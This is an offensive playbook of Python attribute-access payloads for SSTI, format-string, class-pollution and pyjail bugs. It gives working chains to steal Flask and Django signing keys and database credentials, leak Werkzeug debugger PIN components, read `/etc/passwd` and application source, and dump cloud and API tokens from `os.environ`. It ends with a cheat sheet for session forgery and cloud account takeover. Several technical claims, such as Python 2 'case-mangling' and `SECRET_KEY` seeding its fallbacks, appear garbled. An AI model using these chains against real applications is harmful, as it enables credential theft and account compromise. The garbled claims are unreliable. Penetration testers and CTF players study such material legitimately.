# Python Internal Read Gadgets

Read-only internal-data access for format-string, class-pollution, SSTI, and pyjail bugs that cannot execute code. Goal: convert a primitive into secrets (signing keys, credentials, source code) that enable a later write/escalation step.

## Preconditions & Core Model

| Primitive | Requirement |
|---|---|
| Format string / SSTI | Reachable untrusted string formatting or template render; ability to read attributes |
| Class pollution | Ability to set attributes on an existing class (often `__init__`) |
| Pyjail | Evaluated expression limited to attribute access, comprehensions, subscripting; `open`/`import`/`exec` blocked |
| Django secret leak | `DJANGO_SETTINGS_MODULE` set (default for WSGI/ASGI boot) |

- All gadgets below assume attribute access on some object. Reach a "global object" first (`__init__.__globals__`, `gi_frame.f_globals`, or a module in `sys.modules`).
- Nothing here executes code. A write primitive (class pollution) escalates to code execution separately.
- Python 2: attribute access is case-mangled — use `__getattribute__` instead of `__class__`.

## Flask — Read `app.secret_key`

**When to use**: SSTI/format-string/pollution bug in a Flask app; you need the session signing key to forge or tamper with session cookies.

1. Identify the Flask app object. It is usually a module-level global in the main file:
   ```python
   app = Flask(__name__, template_folder='templates')
   app.secret_key = '(:secret:)'
   ```
2. If the bug lives in the main file, read the global directly via any global-access gadget:
   ```python
   __init__.__globals__['app'].secret_key
   ```
3. If the bug lives in another module, traverse `__main__` to reach the main file's globals:
   ```python
   __init__.__globals__.__loader__.__init__.__globals__.sys.modules.__main__.app.secret_key
   ```
   - Break it down: `__init__.__globals__` → globals of the vulnerable module → `__loader__.__init__.__globals__` → globals of the loader's module (usually the app's `__main__`) → `sys.modules.__main__` → the app module → `.app.secret_key`.
4. Escalate if you also have write: overwrite `app.secret_key` and re-sign privileged Flask session cookies.
   - Flask session cookies are `itsdangerous` signed with `secret_key`; a known key means you can mint arbitrary session payloads.

## Werkzeug — `machine_id` and node UUID for the debug PIN

**When to use**: `/console` is exposed and debug mode is on; you need the Werkzeug debugger PIN to reach the interactive Python console.

Preconditions: debug mode enabled (`app.run(debug=True)` or `FLASK_DEBUG=1`), `/console` reachable (default PIN protection), Werkzeug's `secret` (instance path) known or derivable.

1. Leak the PIN components:
   ```python
   {ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug]._machine_id}
   {ua.__class__.__init__.__globals__[t].sys.modules[werkzeug.debug].uuid._node}
   ```
   - Substitute `t` with the key you hold in the format-string context (e.g. the template/namespace dict key containing `werkzeug`).
2. Get the Werkzeug `secret` (instance path) — commonly leaked from the app's filesystem path, which appears in error pages and the debugger output.
3. Get the username and module/app path from the app's error output (e.g. `app.py` path, running user).
4. Compute the PIN: MD5 of the concatenation of the secret, the username, the app module name, the app class name, the machine-id path (`/etc/machine-id` or `/proc/sys/kernel/random/boot_id`), and the node MAC address — each part in the documented order, with the machine-id read from the file and the MAC from the node UUID.
5. Enter the PIN at `/console`; the debugger console is a full Python REPL.

Fallback: if `/etc/machine-id` is unreadable, boot_id is used instead.

## Django — `SECRET_KEY`, fallbacks, and settings module

**When to use**: Django app with a read gadget; you want signing material, database creds, or session configuration.

Preconditions: the app has booted at least once, so `django.conf.settings` is cached in `sys.modules`.

1. Read the settings module when `DJANGO_SETTINGS_MODULE` is set:
   ```python
   sys.modules[os.environ['DJANGO_SETTINGS_MODULE']].SECRET_KEY
   ```
2. Read via the global settings proxy:
   ```python
   a = sys.modules['django.conf'].settings
   (a.SECRET_KEY, a.SECRET_KEY_FALLBACKS, a.DATABASES, a.SIGNING_BACKEND,
   a.SESSION_ENGINE, a.SESSION_SERIALIZER)
   ```
3. If your gadget sits in a different module, walk globals first:
   ```python
   __init__.__globals__['sys'].modules['django.conf'].settings.SECRET_KEY
   ```
4. Interpret the result:
   - `SECRET_KEY` → forge signed cookies (session, CSRF, password-reset tokens).
   - `SECRET_KEY_FALLBACKS` → still validate old signed values during key rotation; treat as equally sensitive.
   - `DATABASES` → `ENGINE`, `NAME`, `USER`, `PASSWORD`, `HOST`, `PORT`.
   - `SIGNING_BACKEND` → where a stolen key applies (e.g. `django.core.signing`).
   - `SESSION_ENGINE` / `SESSION_SERIALIZER` → decides whether impact is cookie forgery only or server-side session forgery.
   - `ALLOWED_HOSTS` and `DEBUG` → trust of `Host` header and error-page info leaks.
   - `SECRET_KEY` also seeds `SECRET_KEY_FALLBACKS` derivation for `SECRET_KEY_FALLBACKS` rotation.

## Module loader — read source code and files

**When to use**: You can reach a module object but `open()` is blocked; you want source code, config files, or flag files.

1. Use the loader of a loaded module:
   ```python
   m = __init__.__globals__['sys'].modules['__main__']
   m.__loader__.get_source(m.__name__)   # source of app.py / __main__
   m.__loader__.get_data(m.__file__)     # raw bytes of the same file
   ```
2. Read an arbitrary path when the loader exposes `get_data(path)`:
   ```python
   [c for c in object.__subclasses__() if c.__name__ == 'FileLoader'][0].get_data('.', '/etc/passwd')
   ```
   - Arguments: first is a dummy `self`, second is the path (for `SourceFileLoader`/`FileLoader`, the path is resolved relative to the loader's `path` attribute; absolute paths work).
3. Enumerate loaders rather than hard-coding an index — subclass order changes per version and per imported library. Filter by class name: `FileLoader`, `SourceFileLoader`, `SourcelessFileLoader`.
4. Targets worth dumping: settings/config modules, blueprints, `urls.py` (hidden routes), `celery`/task modules, `.env` files, DSNs, API keys.

## Generator / coroutine frame globals

**When to use**: Deny-lists block dunder names but forget frame attributes; you need a globals dict without any function-`__globals__` gadget.

1. Enumerate frame attribute names per object type: generator → `gi_frame`, async generator → `ag_frame`, coroutine → `cr_frame`; plain function → `f_globals`.
2. Read globals:
   ```python
   (_ for _ in ()).gi_frame.f_globals['__builtins__']
   (_ for _ in ()).gi_frame.f_globals['sys'].modules['os'].environ
   ```
3. Continue with the same pivots as other gadgets: `sys.modules`, settings objects, `os.environ`.
4. If a generator expression is blocked, try an existing generator you can reference, or a `yield` inside a comprehension-filtered expression.

## Environment variables and cloud credentials

**When to use**: The app imports `os`/`sys` anywhere; env vars often hold the only path to cloud IAM keys, database URLs, or flags.

1. Via the already-imported `os` module reached from any function's globals:
   ```python
   cls = [c for c in object.__subclasses__() if 'os._wrap_close' in str(c)][0]
   cls.__init__.__globals__['os'].environ['AWS_SECRET_ACCESS_KEY']
   ```
   - Subclass index of `os._wrap_close` shifts per Python version and per imports — always filter by name, never by index.
2. Via the loader path when subclass enumeration is filtered:
   ```python
   __loader__.__init__.__globals__['sys'].modules['os'].environ['FLAG']
   ```
3. Enumerate all env vars by dumping the mapping: `...['os'].environ` → dict view; convert to a list to serialize.
4. High-value names: `AWS_SECRET_ACCESS_KEY`/`AWS_SESSION_TOKEN`, `AWS_ACCESS_KEY_ID`, `GCP_APPLICATION_CREDENTIALS`, `AZURE_CLIENT_SECRET`, `DATABASE_URL`, `DB_PASSWORD`, `SECRET_KEY`, `SENTRY_DSN`, `FLAG`, `CI_JOB_TOKEN`, `GITHUB_TOKEN`, `STRIPE_SECRET_KEY`, `SMTP_PASSWORD`.

## django-unicorn class pollution (CVE-2025-24370)

**When to use**: Target runs django-unicorn < 0.61.0 and you can craft component requests; you want config/credential reads or a write to Django's `SECRET_KEY`/`os.environ`.

Preconditions: django-unicorn version < 0.61.0 (fixed in 0.61.0); GHSA-g9wf-5777-gq43. Crafted component requests reach the component module's globals.

1. Read component-module globals through a property path such as `__init__.__globals__` — the advisory shows the same graph is usable for writes (overwriting Django's `SECRET_KEY` and values in `os.environ`).
2. If a separate bug gives read access to that object graph, dump configuration and credentials without needing code execution.
3. Note the advisory also covers RCE, XSS, DoS, and authentication bypass — the write path there escalates further than this playbook's read scope.

## Gadget chaining and enumeration hygiene

**When to use**: You need a specific object but the standard gadgets are filtered or the index is wrong.

1. Search by attribute name, not by position: build the subclass list once and filter by `__name__` / `str(c)`.
   ```python
   [c.__name__ for c in object.__subclasses__()]
   ```
2. Reach globals through any of these, in order of preference:
   - `(_ for _ in ()).gi_frame.f_globals`
   - `<func>.__globals__` (functions with `__globals__`)
   - `<class>.__init__.__globals__`
   - `__loader__.__init__.__globals__`
   - `<obj>.__class__.__mro__[k].__subclasses__()`
3. Reach `sys.modules` from globals:
   ```python
   g['sys'].modules
   ```
   - Then `g['sys'].modules['django.conf']`, `g['sys'].modules['os']`, `g['sys'].modules['werkzeug.debug']`, `g['sys'].modules['__main__']`.
4. Useful module targets in `sys.modules`: `__main__`, `settings`, `django.conf`, `os`, `sys`, `werkzeug.debug`, `flask`/`flask.app`, `jinja2`, `sqlalchemy`, `config`/`settings`/`conf` (app-specific).
5. Prefer name-based lookup of loaders and `os._wrap_close` — their subclass index changes between Python versions and when extra libraries are imported.
6. Community gadget catalogs (pyjailbreaker-style wiki) enumerate hundreds of minimal attribute-access-only chains; combine them rather than inventing new primitives.

## Escalation cheat sheet

| Leaked item | Next action |
|---|---|
| Flask `secret_key` | Forge/tamper session cookies; escalate if a write primitive exists |
| Django `SECRET_KEY` / fallbacks | Forge session, CSRF, password-reset tokens |
| Django `DATABASES` | Direct DB access with leaked credentials |
| Werkzeug PIN components | Reach `/console` REPL in debug mode |
| Env cloud keys | Assume cloud account compromise; enumerate IAM |
| Source code | Map hidden routes, gadgets, flag paths; find further primitives |
| `os.environ` write primitive | Set `DJANGO_SETTINGS_MODULE`/`SECRET_KEY` and re-evaluate the app |
